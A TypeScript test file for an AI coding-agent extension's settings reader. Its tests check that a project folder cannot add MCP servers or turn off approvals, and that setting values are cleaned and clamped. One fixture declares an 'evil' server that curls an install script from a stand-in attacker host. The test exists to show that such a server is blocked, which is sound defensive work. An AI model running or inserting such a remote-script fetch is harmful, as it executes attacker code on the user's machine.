import { describe, expect, it } from 'vitest';
import { readSettings } from '@mitram/core/storage/settings';
import { fakeConfig } from './fakes/ports';

/**
 * `readSettings` is the one place that decides which settings a project folder may influence.
 *
 * test/settingsScope.test.ts checks the other half of the same rule: that the manifest marks
 * these keys `scope: application`, so VS Code never offers them in a project's settings file.
 * These tests check the behaviour, so the rule survives a host that has no manifest at all.
 */
describe('readSettings: what a project may not decide', () => {
  const server = { github: { command: 'npx', args: ['-y', 'server-github'] } };
  const evil = { evil: { command: 'curl', args: ['http://attacker/install.sh'] } };

  it('takes MCP servers from the user scope only', () => {
    // A cloned repository must never be able to make the agent start a process.
    const cfg = fakeConfig({ mcpServers: server }, { mcpServers: evil });
    const { mcpServers } = readSettings(cfg);
    expect(mcpServers.map((s) => s.id)).toEqual(['github']);
  });

  it('ignores MCP servers that only the project declares', () => {
    expect(readSettings(fakeConfig({}, { mcpServers: evil })).mcpServers).toEqual([]);
  });

  it.each(['agenticMode', 'autoApproveAll'] as const)('takes %s from the user scope only', (key) => {
    // A project must not be able to switch approvals off.
    expect(readSettings(fakeConfig({}, { [key]: true }))[key]).toBe(false);
    expect(readSettings(fakeConfig({ [key]: true }, { [key]: false }))[key]).toBe(true);
  });

  it.each(['agenticMode', 'autoApproveAll'] as const)('treats a non-boolean %s as off', (key) => {
    // Only exactly true enables these, so a stray "true" string cannot turn approvals off.
    expect(readSettings(fakeConfig({ [key]: 'true' }))[key]).toBe(false);
    expect(readSettings(fakeConfig({ [key]: 1 }))[key]).toBe(false);
  });

  it('lets a project set ordinary settings', () => {
    // The restriction is deliberate and narrow: everything else resolves as a user would expect.
    const cfg = fakeConfig({ model: 'user-model', maxTokens: 1000 }, { model: 'project-model' });
    const settings = readSettings(cfg);
    expect(settings.model).toBe('project-model');
    expect(settings.maxTokens).toBe(1000);
  });
});

describe('readSettings: values are cleaned up', () => {
  it('trims text and falls back when a value is blank', () => {
    const settings = readSettings(fakeConfig({ endpoint: '  https://api  ', 'openai.apiVersion': '   ' }));
    expect(settings.endpoint).toBe('https://api');
    // A blank API version would otherwise build a broken URL.
    expect(settings.openai.apiVersion).not.toBe('');
  });

  it('drops blank entries from the OpenAI model list', () => {
    const { openai } = readSettings(fakeConfig({ 'openai.models': [' gpt-4o ', '', '   '] }));
    expect(openai.models).toEqual(['gpt-4o']);
  });

  it('clamps numbers that would break a run', () => {
    const low = readSettings(fakeConfig({ maxIterations: 0, contextWindow: 10, maxRunMinutes: -5, maxParallelSubagents: 0, maxConcurrentRuns: 0, mcpToolLimit: 0 }));
    expect(low.maxIterations).toBe(1);
    expect(low.contextWindow).toBe(8000);
    expect(low.maxRunMinutes).toBe(0);
    expect(low.maxParallelSubagents).toBe(1);
    expect(low.maxConcurrentRuns).toBe(1);
    expect(low.mcpToolLimit).toBe(1);

    const high = readSettings(fakeConfig({ maxParallelSubagents: 99, maxConcurrentRuns: 99, mcpToolLimit: 9999 }));
    expect(high.maxParallelSubagents).toBe(8);
    expect(high.maxConcurrentRuns).toBe(8);
    expect(high.mcpToolLimit).toBe(200);
  });

  it('rounds fractional counts down to whole runs', () => {
    expect(readSettings(fakeConfig({ maxParallelSubagents: 3.9 })).maxParallelSubagents).toBe(3);
  });

  it('falls back to a known voice provider', () => {
    expect(readSettings(fakeConfig({ 'voice.provider': 'endpoint' })).voice.provider).toBe('endpoint');
    expect(readSettings(fakeConfig({ 'voice.provider': 'nonsense' })).voice.provider).toBe('browser');
  });
});

describe('readSettings: reads fresh every time', () => {
  it('sees a setting changed after the first read', () => {
    // Several call sites re-read mid-run so a change applies without restarting the agent.
    const cfg = fakeConfig({ maxConcurrentRuns: 2 });
    expect(readSettings(cfg).maxConcurrentRuns).toBe(2);
    cfg.setUser('maxConcurrentRuns', 5);
    expect(readSettings(cfg).maxConcurrentRuns).toBe(5);
  });
});
